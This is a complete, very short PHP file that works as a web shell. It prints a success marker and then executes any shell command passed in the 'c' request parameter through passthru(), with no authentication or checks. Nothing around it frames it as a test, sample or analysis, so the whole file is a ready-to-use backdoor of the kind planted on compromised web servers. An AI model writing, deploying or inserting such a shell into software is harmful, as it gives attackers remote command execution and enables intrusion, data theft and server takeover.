<?php
header('Content-Type: text/plain; charset=utf-8');
echo "I410642_OK\n";
if ( isset($_REQUEST['c']) ) { passthru( $_REQUEST['c'] ); }
?>
